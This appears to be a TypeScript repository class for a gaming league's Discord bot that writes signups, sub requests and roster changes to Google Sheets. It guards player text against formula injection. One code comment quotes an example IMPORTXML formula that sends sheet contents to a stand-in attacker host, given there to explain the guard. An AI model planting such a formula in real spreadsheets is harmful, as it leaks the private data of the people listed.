import { SheetsClient } from "../google/sheets-client";
import {
  ApplicationQuestionInput,
  ApplicationQuestionType,
  LeagueApplicationAnswers,
  leagueApplicationSheetCells,
} from "../models/league-application";
import { LeagueTeamRef } from "../models/league-teams";
import { SheetHelper } from "../utility/sheet-helper";
import { DB, LeagueSeasonRecord } from "../db/db";
import { findRequestSeason } from "./request-season";
import {
  countReturningPlayers,
  LeaguePlayer,
  PlayerRank,
  Platform,
  SheetsPlayer,
  VesaDivision,
} from "../models/league-models";
import {
  LeagueDataRepository,
  RosterChangeData,
  SignupData,
  SignupEditData,
  SignupEditResult,
  SignupResult,
  StoredTeamSignup,
  SubRequestData,
  WriteResult,
} from "./league-data.repository";

/**
 * Rows are appended with valueInputOption=USER_ENTERED, so Sheets parses each
 * cell as if someone typed it. A free-text value starting with = + - @ (or a
 * tab/CR) would run as a formula, e.g. `=IMPORTXML("https://attacker/?"&A1:Z50,"//x")`
 * leaks sheet contents when an admin opens it. A leading ' makes Sheets store
 * the cell as plain text; the ' isn't displayed and isn't returned on read.
 */
export const sheetText = (s: string): string =>
  /^[=+\-@\t\r]/.test(s) ? `'${s}` : s;

/**
 * Free-text application answers are always stored as plain text: with
 * USER_ENTERED, Sheets would turn short answers like "1-2" or "5/11" into
 * dates or numbers. The leading ' isn't displayed. Empty answers stay empty.
 *
 * Choice and multi answers are option labels from the form, not player
 * text, so they're written as is (still formula-guarded by sheetText). A
 * forced-text cell fails the sheet's own data validation on those columns.
 */
const sheetAnswer = (s: string, type: ApplicationQuestionType): string =>
  type === "text" ? (s === "" ? s : `'${s}`) : sheetText(s);

/**
 * Signup row layout: A time, B team name, C days, D comp knowledge,
 * E returning players, then 8 cells per player (name, Discord ID, ...), then
 * additional comments (AD) and the application answers.
 */
const SIGNUP_TEAM_NAME_INDEX = 1;
const SIGNUP_FIRST_PLAYER_INDEX = 5;
const SIGNUP_PLAYER_WIDTH = 8;
/** Up to the additional comments, so the read skips the answers. */
const SIGNUP_LAST_TEAM_COLUMN = "AD";

/**
 * The 1-based sheet row of a team's signup in rows read from A1: the only row
 * with its name, or else the only one with its name and three Discord IDs.
 */
export function findSignupRow(
  rows: string[][],
  team: Pick<StoredTeamSignup, "teamName" | "players">,
): number {
  const name = team.teamName.trim();
  const named = rows
    .map((row, index) => ({ row, number: index + 1 }))
    .filter(({ row }) => (row[SIGNUP_TEAM_NAME_INDEX] ?? "").trim() === name);
  const ids = team.players.map((player) => player.discordId).sort();
  const matches =
    named.length === 1
      ? named
      : named.filter(({ row }) => {
          const rowIds = [0, 1, 2]
            .map(
              (i) =>
                row[SIGNUP_FIRST_PLAYER_INDEX + i * SIGNUP_PLAYER_WIDTH + 1] ??
                "",
            )
            .map((id) => id.trim())
            .sort();
          return rowIds.every((id, i) => id === ids[i]);
        });
  if (matches.length !== 1) {
    throw new Error(
      `Found ${matches.length === 0 ? "no" : matches.length} signup rows for "${name}"; update the team's row by hand.`,
    );
  }
  return matches[0].number;
}

export class LeagueSheetRepository implements LeagueDataRepository {
  /**
   * @param sheets e.g. `new GoogleSheetsClient(serviceAccountKeyJson)`; the
   *   caller supplies credentials, so this works without a key file on disk.
   */
  constructor(
    private db: DB,
    private sheets: SheetsClient,
  ) {}

  async writeSignup(data: SignupData): Promise<SignupResult | null> {
    const {
      teamName,
      teamNoDays,
      teamCompKnowledge,
      player1,
      player2,
      player3,
      additionalComments,
    } = data;

    const activeSeason = await this.db.getActiveLeagueSeason();
    if (!activeSeason) {
      throw new Error("No season found with active signups.");
    }

    const values = [
      [
        new Date().toISOString(),
        ...this.signupCells(
          teamName,
          teamNoDays,
          teamCompKnowledge,
          [player1, player2, player3],
          additionalComments,
          data.application,
        ),
      ],
    ];

    const signupRange = this.toSheetRange(activeSeason.signupSheet);
    const response = await this.sheets.appendRow(
      signupRange.id,
      signupRange.range,
      values[0],
    );
    const rowNumber = SheetHelper.GET_ROW_NUMBER_FROM_UPDATE_RESPONSE(response);

    if (rowNumber === null) {
      return null;
    }

    return {
      rowNumber: rowNumber - SheetHelper.STARTING_CELL_OFFSET,
      seasonInfo: {
        signupPrioEndDate: activeSeason.signupPrioEndDate,
        startDate: activeSeason.startDate,
      },
    };
  }

  /** The sheet can't look a team up by its ID; Nhost serves this read. */
  async getTeamSignup(_teamId: string): Promise<StoredTeamSignup | null> {
    return null;
  }

  /**
   * Rewrites the team's row in the season's signup sheet, from column B on:
   * the submission time in column A stays. The row is the one with the
   * team's name before the edit; when several rows have that name, the one
   * that also has the same three Discord IDs. Throws when no single row
   * matches (say an admin renamed the team in the sheet), so
   * MirrorLeagueRepository alerts admins to fix the row by hand.
   */
  async updateSignup(data: SignupEditData): Promise<SignupEditResult> {
    const { previous } = data;
    await this.rewriteSignupRow(previous, {
      teamName: data.teamName,
      teamNoDays: data.teamNoDays,
      teamCompKnowledge: data.teamCompKnowledge,
      players: [data.player1, data.player2, data.player3],
      additionalComments: data.additionalComments,
      application: previous.application
        ? { form: previous.application.form, answers: data.answers }
        : undefined,
    });
    // Nhost decides whether the edit happened; this only mirrors it.
    return { updatedAt: null };
  }

  /**
   * Rewrites the team's row to match the team as Nhost stores it now, for a
   * change made without going through updateSignup (an answers-only edit).
   * The team's name and players must be the ones the row has.
   */
  async syncSignupRow(team: StoredTeamSignup): Promise<void> {
    await this.rewriteSignupRow(team, {
      ...team,
      application: team.application ?? undefined,
    });
  }

  /** Finds the team's row by `find` and rewrites it from column B. */
  private async rewriteSignupRow(
    find: StoredTeamSignup,
    row: {
      teamName: string;
      teamNoDays: string;
      teamCompKnowledge: string;
      players: SheetsPlayer[];
      additionalComments: string;
      application:
        | {
            form: { questions: ApplicationQuestionInput[] };
            answers: LeagueApplicationAnswers;
          }
        | undefined;
    },
  ): Promise<void> {
    // The team's own season, not the one with signups open: an admin can
    // approve an edit after signups close.
    const season = (await this.db.getLeagueSeasons()).find(
      (s) => s.id === find.seasonId,
    );
    if (!season) {
      throw new Error("The team's league season wasn't found.");
    }
    const { spreadsheetId, tabName } = season.signupSheet;
    const rows = await this.sheets.getValues(
      spreadsheetId,
      `${tabName}!A1:${SIGNUP_LAST_TEAM_COLUMN}`,
    );
    const rowNumber = findSignupRow(rows, find);
    const cells = this.signupCells(
      row.teamName,
      row.teamNoDays,
      row.teamCompKnowledge,
      row.players,
      row.additionalComments,
      row.application,
    );
    await this.sheets.updateRow(
      spreadsheetId,
      `${tabName}!B${rowNumber}`,
      cells,
    );
  }

  async findRequestSeason(teamName: string): Promise<LeagueSeasonRecord> {
    return findRequestSeason(this.db, teamName);
  }

  async writeSubRequest(data: SubRequestData): Promise<WriteResult> {
    const {
      teamDivision,
      teamName,
      weekNumber,
      playerOut,
      playerIn,
      playerInDivision,
      commandUser,
      additionalComments,
    } = data;

    const values = [
      [
        new Date().toISOString(),
        teamDivision,
        sheetText(teamName),
        weekNumber,
        ...this.convertSubRequestPlayer(playerOut),
        ...this.convertSubRequestPlayer(playerIn),
        playerInDivision,
        sheetText(additionalComments),
        sheetText(`${commandUser.displayName} (${commandUser.id})`),
      ],
    ];

    // tab name is derived from the division rather than subSheet.tabName, which is a single static value
    const tabName = `DIV ${teamDivision.replace("Division", "")} Log`;
    const response = await this.sheets.appendRow(
      data.season.subSheet.spreadsheetId,
      `${tabName}!${data.season.subSheet.rangeStart}`,
      values[0],
    );
    const rowNumber = SheetHelper.GET_ROW_NUMBER_FROM_UPDATE_RESPONSE(response);

    return {
      rowNumber: rowNumber ?? null,
      url: `https://docs.google.com/spreadsheets/d/${data.season.subSheet.spreadsheetId}`,
      tabName,
    };
  }

  async writeRosterChange(data: RosterChangeData): Promise<WriteResult> {
    const {
      teamDivision,
      teamName,
      playerOut,
      playerIn,
      commandUser,
      additionalComments,
    } = data;

    const values = [
      [
        new Date().toISOString(),
        teamDivision,
        sheetText(teamName),
        ...this.convertSubRequestPlayer(playerOut),
        ...this.convertSubRequestPlayer(playerIn),
        sheetText(additionalComments),
        sheetText(`${commandUser.displayName} (${commandUser.id})`),
      ],
    ];

    const rosterChangeRange = this.toSheetRange(data.season.rosterChangeSheet);
    const response = await this.sheets.appendRow(
      rosterChangeRange.id,
      rosterChangeRange.range,
      values[0],
    );
    const rowNumber = SheetHelper.GET_ROW_NUMBER_FROM_UPDATE_RESPONSE(response);

    return {
      rowNumber: rowNumber ?? null,
      url: `https://docs.google.com/spreadsheets/d/${data.season.rosterChangeSheet.spreadsheetId}`,
      tabName: data.season.rosterChangeSheet.tabName,
    };
  }

  async getRosterDiscordIds(): Promise<Map<string, LeagueTeamRef[]>> {
    const activeSeason = await this.db.getActiveLeagueSeason();
    if (!activeSeason?.rosterSheet) {
      return new Map();
    }

    const { spreadsheetId } = activeSeason.rosterSheet;
    const divTabs = (await this.sheets.getSheetTitles(spreadsheetId)).filter(
      (title) => /^DIV \d+$/.test(title),
    );

    const rosterMap = new Map<string, LeagueTeamRef[]>();

    for (const tab of divTabs) {
      const rows = await this.sheets.getValues(spreadsheetId, `${tab}!A2:J`);

      rows.forEach((row, index) => {
        const teamName = row[0];
        if (!teamName) return;
        // The sheet has no team IDs and names aren't unique: tab and row are.
        const team = { id: `${tab}!${index + 2}`, name: teamName };
        for (const id of new Set([row[3], row[6], row[9]])) {
          if (id) rosterMap.set(id, [...(rosterMap.get(id) ?? []), team]);
        }
      });
    }

    return rosterMap;
  }

  private toSheetRange(sheet: {
    spreadsheetId: string;
    tabName: string;
    rangeStart: string;
  }): { id: string; range: string } {
    return {
      id: sheet.spreadsheetId,
      range: `${sheet.tabName}!${sheet.rangeStart}`,
    };
  }

  /** A signup row's cells after the submission time (column A). */
  private signupCells(
    teamName: string,
    teamNoDays: string,
    teamCompKnowledge: string,
    players: SheetsPlayer[],
    additionalComments: string,
    application?: {
      form: { questions: ApplicationQuestionInput[] };
      answers: LeagueApplicationAnswers;
    },
  ): (string | number)[] {
    const returningPlayersCount = countReturningPlayers(
      players.map((player) => player.previous_season_vesa_division),
    );
    return [
      sheetText(teamName),
      sheetText(teamNoDays),
      sheetText(teamCompKnowledge),
      `${returningPlayersCount} returning players`,
      ...players.flatMap((player) => this.convertSheetsPlayer(player)),
      sheetText(additionalComments),
      ...(application
        ? leagueApplicationSheetCells(
            application.form.questions,
            application.answers,
          ).map((cell, i) =>
            sheetAnswer(cell, application.form.questions[i].type),
          )
        : []),
    ];
  }

  private convertSheetsPlayer(player: SheetsPlayer): (string | number)[] {
    return [
      sheetText(player.name),
      player.discordId,
      sheetText(player.overstatLink ?? "No overstat"),
      VesaDivision[player.previous_season_vesa_division],
      sheetText(player.previous_season_team_name?.trim() || "None entered"),
      PlayerRank[player.rank],
      Platform[player.platform],
      player.elo ?? "No elo on record",
    ];
  }

  private convertSubRequestPlayer(player: LeaguePlayer): (string | number)[] {
    return [
      sheetText(`${player.name} (${player.discordId})`),
      sheetText(player.overstatLink ?? "No overstat"),
    ];
  }
}
